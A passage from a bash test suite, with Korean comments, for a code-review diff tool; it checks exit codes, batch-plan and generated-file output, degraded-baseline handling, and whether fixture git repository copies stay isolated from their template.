  OUT=$(cd "$R" && PATH="$shim:$PATH" bash "$RDIFF" --dir "$D" --iter 1 --mode session 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 4 "rc 4"
  [ ! -e "$D/review-i1.diff" ] && ok "review-i1.diff 가 없다" || no "review-i1.diff 가 남았다"
  [ ! -e "$D/review-i1.batches" ] && ok "review-i1.batches 가 없다" || no "review-i1.batches 가 남았다"
}

# 기준선을 풀지 못한 갈래 — 새 여섯 줄이 모두 - 이고 묶음 계획 파일은 있고 비었다.
case_size_degraded_baseline() {
  echo "[크기 — 기준선을 풀지 못하면]"
  mkfix
  g "$R" checkout -q --detach
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  local k six=""
  for k in generated_excluded generated_flagged generated_kept large_files too_large batches; do six="$six$(field "$k" "$OUT") "; done
  assert_eq "$six" "- - - - - - " "새 여섯 줄이 모두 -"
  [ -f "$D/review-i1.batches" ] && [ ! -s "$D/review-i1.batches" ] \
    && ok "review-i1.batches 는 있고 0바이트" || no "review-i1.batches 가 없거나 비지 않았다"
}

# gen-files 의 첫 여섯 줄은 stdout 의 새 여섯 줄과 같은 차례 · 값이다(AC12 앞).
case_gen_files_head_shape() {
  echo "[gen-files — 수 여섯 줄이 맨 위에]"
  mk_large_alone
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(head -n 6 "$D/review-i1.gen-files" 2>/dev/null | sed 's/:.*//' | tr '\n' ' ')" \
    "generated_excluded generated_flagged generated_kept large_files too_large batches " "첫 여섯 줄의 키 차례"
  assert_eq "$(head -n 6 "$D/review-i1.gen-files" 2>/dev/null)" "$(tail -n 6 <<< "$OUT")" "첫 여섯 줄의 값이 stdout 과 같다"
  assert_eq "$(field batches "$OUT")" 2 "이 출력은 큰 파일이 있는 출력이다(batches: 2)"
}

copy_is_own() {   # copy_is_own <사본 A> <사본 R> <이름> — A · R 이 리포이고, R 의 origin 이 그 사본의 A 이고, .git 에 견본 경로가 없고, index stat 이 낡지 않았다
  local a="$1" r="$2" n="$3" url got hits
  # 사본이 없으면 아래 확인들이 빈 값 · 없는 경로로 통과한다 — 리포인지 먼저 본다.
  [ -d "$a/.git" ] && [ -d "$r/.git" ] && ok "$n 사본: A · R 이 git 리포다" || no "$n 사본: A 또는 R 이 리포가 아니다"
  url=$(git -C "$r" remote get-url origin)
  # url 이 비면 cd "" 가 지금 폴더에 머물러 그 폴더를 origin 으로 견준다 — 비교 전에 따로 실패한다.
  got=$([ -n "$url" ] && cd "$url" 2>/dev/null && pwd -P)
  if [ -z "$url" ]; then
    no "$n 사본: R 의 origin 이 비었다"
  elif [ -n "$got" ] && [ "$got" = "$(cd "$a" 2>/dev/null && pwd -P)" ]; then
    ok "$n 사본: R 의 origin 이 그 사본의 A 다"
  else
    no "$n 사본: R 의 origin 이 그 사본의 A 가 아니다"; printf '      origin: %s\n      A:      %s\n' "$url" "$a"
  fi
  hits=$(grep -rlF -e "$_RD_TPL" -e "$(cd "$_RD_TPL" 2>/dev/null && pwd -P || echo "$_RD_TPL")" "$a/.git" "$r/.git" 2>/dev/null)
  assert_eq "$hits" "" "$n 사본: A · R 의 .git 에 견본 경로가 없다"
  git -C "$r" diff-files --quiet && ok "$n 사본: R 에서 diff-files 가 바뀐 파일을 내지 않는다(index stat 이 낡지 않음)" \
    || no "$n 사본: R 에서 diff-files 가 바뀐 파일을 낸다(index stat 이 낡음)"
}

# mkfix 가 주는 A · R 은 견본의 사본이다 — 사본끼리, 사본과 견본이 상태를 나누지 않는다.
# 목록 맨 끝에 두어 앞 케이스들이 견본의 HEAD 를 옮겼는지(커밋) · 작업 트리를 바꿨는지 · worktree 를 등록했는지 ·
# 로컬 git 설정이나 .git/hooks 를 바꿨는지도 본다.
case_mkfix_copies_are_isolated() {
  echo "[mkfix 사본 — 사본끼리 · 견본과 상태를 나누지 않는다]"
  local a1 r1 c
  mkfix; a1="$A"; r1="$R"
  g "$r1" commit -q --allow-empty -m only-in-first
  c=$(git -C "$r1" rev-parse HEAD)
  mkfix
  if git -C "$R" cat-file -e "$c^{commit}" 2>/dev/null || git -C "$A" cat-file -e "$c^{commit}" 2>/dev/null; then
    no "첫 사본 R 에 더한 커밋이 둘째 사본에 있다"
  else
    ok "첫 사본 R 에 더한 커밋이 둘째 사본(A · R)에 없다"
  fi
  copy_is_own "$a1" "$r1" 첫
  copy_is_own "$A" "$R" 둘째
  assert_eq "$(git -C "$_RD_TPL/A" worktree list --porcelain 2>/dev/null | grep -c '^worktree ') $(git -C "$_RD_TPL/R" worktree list --porcelain 2>/dev/null | grep -c '^worktree ')" \
    "1 1" "견본 A · R 에 등록된 worktree 는 저 자신 하나다"
  assert_eq "$(git -C "$_RD_TPL/A" rev-parse HEAD 2>/dev/null) $(git -C "$_RD_TPL/R" rev-parse HEAD 2>/dev/null)" \
    "$C0 $C0" "견본 A · R 의 HEAD 는 c0 그대로다"
  assert_eq "$(git -C "$_RD_TPL/A" --no-optional-locks status --porcelain --untracked-files=all 2>&1; git -C "$_RD_TPL/R" --no-optional-locks status --porcelain --untracked-files=all 2>&1)" \
    "" "견본 A · R 의 작업 트리는 깨끗하다"
  assert_eq "$(tpl_git_state "$_RD_TPL/A")" "$_RD_GIT_A" "견본 A 의 로컬 git 설정 · hooks 는 지은 때 그대로다"
  assert_eq "$(tpl_git_state "$_RD_TPL/R")" "$_RD_GIT_R" "견본 R 의 로컬 git 설정 · hooks 는 지은 때 그대로다"
}

case_session_includes_untracked
case_binary_attr_not_reviewed
case_binary_nul_not_reviewed
case_binary_png_bytes_not_in_diff
case_binary_deleted_flagged
case_binary_mode_only_not_degraded
case_text_only_not_degraded
case_session_doc_excluded
case_range_uses_frozen_pair
case_topic_uses_boundary_tree
case_settings_change_falls_back
case_filtered_empty
case_degraded_session
case_no_mode_file
case_no_default_branch_session
case_paths_mode
case_no_ext_diff
case_no_textconv
case_doc_rename
case_literal_pathspecs_env
case_self_state_not_reviewed
case_self_state_grammar
case_grammar_covers_state_file_format
case_grammar_covers_p2_names
case_grammar_covers_critique_names
case_grammar_covers_temp_names
case_self_state_bound_to_run_dir
case_unregistered_worktree_folder_disclosed
case_dir_outside_repo_skips_nothing
case_excluded_prefix_not_swallowed
case_name_reconcile_catches_missing
case_all_excluded_no_pathspec
case_other_session_worktree_degraded
case_codex_copy_and_files
case_user_worktree_still_disclosed
case_branch_holding_same_name_worktree
case_branch_holding_other_session_name_worktree
case_keep_batches
case_mdx_reviewed_as_code
case_nested_repo_disclosed
case_nested_hostile_not_reviewed
case_gitlink_no_git_inside
case_submodule_diff_format_pinned
case_session_staged_gitlink_degraded
case_branch_committed_gitlink_degraded
case_ignore_all_cannot_hide_gitlink
case_topic_new_gitlink_disclosed
case_range_new_gitlink_degraded
case_degraded_blocks_certification
case_untracked_symlink_to_dir
case_dir_link_no_repo_named_dirs
case_tracked_under_self_dir_reviewed
case_settings_local
case_from_subdir
case_usage
case_gen_name_excluded
case_gen_deleted_excluded
case_gen_new_file_flagged
case_gen_base_attr
case_gen_change_attr_flag
case_gen_repo_unset_kept
case_gen_attr_file_edits_ignored
case_gen_change_unset_kept
case_gen_only_generated
case_gen_docs_only_unchanged
case_gen_binary_lock_not_degraded
case_gen_local_attr
case_gen_global_attr_ignored
case_gen_dirname_restored
case_gen_odd_names
case_gen_topic_tree_head
case_gen_paths_mode_only_generated
case_gen_many_excluded
case_gen_failure_stops
case_gen_range_branch_start_reads_merge_base
case_gen_range_trunk_start_reads_start
case_gen_range_no_origin_head_flags_only
case_gen_mode_change_flagged
case_gen_degraded_baseline
case_size_single_batch_unchanged
case_size_large_alone
case_size_flag_small_no_extra_batch
case_size_too_large
case_size_too_large_only
case_size_kept_no_hint
case_size_only_generated_too_large
case_size_odd_names
case_size_planner_failure_stops
case_size_degraded_baseline
case_gen_files_head_shape
case_mkfix_copies_are_isolated
finish
